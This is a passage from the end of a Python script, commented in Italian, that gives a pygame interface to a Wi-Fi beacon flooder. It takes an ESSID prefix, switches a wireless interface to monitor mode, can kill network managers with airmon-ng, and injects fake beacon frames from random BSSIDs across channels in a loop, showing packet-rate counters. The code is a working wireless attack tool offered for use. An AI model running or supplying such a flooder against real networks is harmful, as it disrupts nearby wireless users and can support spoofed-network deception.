            self.flash_surf.set_alpha(int(self.flash))
            c.blit(self.flash_surf, (0, 0))


# ----------------------------------------------------------------------------
# NUOVO FRONT-END PYGAME (prompt + spam screen)
# ----------------------------------------------------------------------------
class PromptScene:
    """Chiede 'Name of ESSID:' e restituisce la stringa."""

    def __init__(self):
        self.font = mono(32, True)
        self.font_small = mono(18)
        self.text = ""
        self.done = False
        self.result = ""

    def handle(self, ev):
        if ev.type == pygame.KEYDOWN:
            if ev.key == pygame.K_RETURN:
                if self.text.strip():
                    self.result = self.text.strip()
                    self.done = True
            elif ev.key == pygame.K_BACKSPACE:
                self.text = self.text[:-1]
            elif ev.unicode and ev.unicode.isprintable():
                if len(self.text) < 32:
                    self.text += ev.unicode

    def update(self, dt):
        pass

    def draw(self, c):
        c.fill(BLACK)
        title = self.font.render("Name of ESSID:", True, WHITE)
        c.blit(title, (W // 2 - title.get_width() // 2, H // 2 - 120))
        box = pygame.Rect(W // 2 - 320, H // 2 - 40, 640, 70)
        pygame.draw.rect(c, WHITE, box, 3)
        cursor = "_" if (pygame.time.get_ticks() // 400) % 2 == 0 else " "
        shown = self.font.render(self.text + cursor, True, WHITE)
        c.blit(shown, (box.x + 20, box.y + 18))
        hint = self.font_small.render("INVIO per confermare  •  ESC per uscire", True, GREY)
        c.blit(hint, (W // 2 - hint.get_width() // 2, box.bottom + 30))


class SpamScene:
    """Esegue lo spam in un thread e mostra log + contatori."""

    def __init__(self, args):
        self.args = args
        self.font = mono(13)
        self.font_big = mono(28, True)
        self.log = []
        self.max_log = 26
        self.total = 0
        self.rounds = 0
        self.start = time.time()
        self.stop = False
        self.error = None
        self.finished = False
        self.iface_name = "?"
        self.t0 = time.time()

    def add_log(self, line):
        self.log.append(line)
        if len(self.log) > self.max_log:
            self.log.pop(0)

    def run_background(self):
        try:
            need("iw")
            need("ip")
            if self.args.kill and shutil.which("airmon-ng"):
                self.add_log("[*] fermo NetworkManager/wpa_supplicant")
                run(["airmon-ng", "check", "kill"])

            state = prepare_monitor(self.args.interface)
            self.iface_name = state.name
            self.add_log(f"[*] interfaccia: {state.name} (monitor)")
            self.add_log(f"[*] canali {self.args.channel_list}")

            try:
                pool = [build_beacon(ssid, random_mac(), not self.args.no_wpa, self.args.password)
                        for ssid in self.args.ssids]

                cache = {}

                def frames_for(ch):
                    if ch not in cache:
                        cache[ch] = [f[:off] + bytes([ch]) + f[off + 1:] for f, off in pool]
                    return cache[ch]

                per_round = len(pool) * len(self.args.channel_list)
                self.add_log(f"[*] {len(pool)} BSSID finti, {per_round} frame/giro")

                start = time.time()
                last = start

                while not self.stop:
                    for ch in self.args.channel_list:
                        if self.stop:
                            break
                        set_channel(state.name, ch)
                        emit(frames_for(ch), state.name, self.args.rate, self.args.fast)
                        self.total += len(pool)
                        self.rounds += 1
                        now = time.time()
                        if now - last >= 1:
                            last = now
                            self.add_log(
                                f"  {self.total} beacon | "
                                f"{self.total / max(now - start, 0.001):.0f} pkt/s | "
                                f"giro {self.rounds} | ch {ch}")
                        if self.args.repeat and self.rounds >= self.args.repeat * len(self.args.channel_list):
                            self.stop = True
                        if self.args.duration and now - start >= self.args.duration:
                            self.stop = True

                self.add_log("[+] spam terminato")
                self.finished = True
            finally:
                if not self.args.no_restore:
                    state.restore()
                    self.add_log(f"[*] {state.name} ripristinata")
        except SystemExit as e:
            self.error = str(e)
            self.finished = True
        except Exception as e:  # noqa: BLE001
            self.error = f"{type(e).__name__}: {e}"
            self.finished = True

    def handle(self, ev):
        if ev.type == pygame.KEYDOWN and ev.key == pygame.K_ESCAPE:
            self.stop = True

    def update(self, dt):
        pass

    def draw(self, c):
        c.fill(BLACK)
        # header
        title = self.font_big.render("BEACON FLOODER — ACTIVE", True, WHITE)
        c.blit(title, (30, 20))
        # stato
        lines = [
            f"ESSID prefix : {self.args.prefix or '(random)'}",
            f"SSIDs        : {self.args.count}",
            f"Interfaccia  : {self.iface_name}",
            f"Canali       : {self.args.channel_list}",
            f"Inviati      : {self.total}",
            f"Giri         : {self.rounds}",
            f"Elapsed      : {time.time() - self.t0:6.1f}s",
        ]
        y = 80
        for ln in lines:
            c.blit(self.font.render(ln, True, WHITE), (30, y))
            y += 18
        # log
        log_y = 80
        log_x = W // 2
        pygame.draw.rect(c, GREY, (log_x - 10, log_y - 10,
                                   W - log_x, H - log_y - 30), 1)
        for i, ln in enumerate(self.log[-self.max_log:]):
            c.blit(self.font.render(ln[:90], True, GREY), (log_x, log_y + i * 16))
        # footer
        if self.finished:
            msg = "COMPLETATO — premi ESC per uscire" if not self.error else f"ERRORE: {self.error}"
            surf = self.font_big.render(msg, True, WHITE if not self.error else (255, 80, 80))
            c.blit(surf, (W // 2 - surf.get_width() // 2, H - 50))
        else:
            hint = self.font.render("ESC per fermare", True, GREY)
            c.blit(hint, (W // 2 - hint.get_width() // 2, H - 30))


class App:
    def __init__(self, args):
        pygame.init()
        self.screen = pygame.display.set_mode((W, H))
        pygame.display.set_caption("Beacon Flooder")
        self.clock = pygame.time.Clock()
        self.scene = Intro()
        self.intro = self.scene
        self.prompt = None
        self.spam = None
        self.args = args
        self.state = "intro"

    def run(self):
        running = True
        while running:
            dt = min(self.clock.tick(FPS) / 1000.0, 0.05)
            for ev in pygame.event.get():
                if ev.type == pygame.QUIT:
                    running = False
                elif ev.type == pygame.KEYDOWN and ev.key == pygame.K_ESCAPE:
                    if self.state == "intro":
                        running = False
                    elif self.state == "spam":
                        if self.spam and not self.spam.finished:
                            self.spam.stop = True
                        else:
                            running = False
                elif self.state == "prompt":
                    self.prompt.handle(ev)
                elif self.state == "spam":
                    self.spam.handle(ev)

            if self.state == "intro":
                self.intro.update(dt)
                self.intro.draw(self.screen)
                if self.intro.done:
                    self.prompt = PromptScene()
                    self.state = "prompt"
            elif self.state == "prompt":
                self.prompt.update(dt)
                self.prompt.draw(self.screen)
                if self.prompt.done:
                    self.args.prefix = self.prompt.result
                    self.args.ssids = build_ssids(self.args)
                    self.spam = SpamScene(self.args)
                    threading.Thread(target=self.spam.run_background, daemon=True).start()
                    self.state = "spam"
            elif self.state == "spam":
                self.spam.update(dt)
                self.spam.draw(self.screen)

            pygame.display.flip()
        pygame.quit()


def main():
    # Pre-parse per permettere --dry-run senza root e senza interfaccia
    args = parse_args()
    conf.verb = 0

    if args.dry_run:
        ssids = build_ssids(args)
        for s in ssids:
            print(repr(s.decode("utf-8", "replace")))
        print(f"\n{len(ssids)} SSID su {len(args.channel_list)} canale/i, "
              f"suffisso da {args.suffix_len}")
        return

    if os.geteuid() != 0:
        sys.exit("serve root per l'iniezione dei pacchetti")

    App(args).run()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print()
        sys.exit(0)
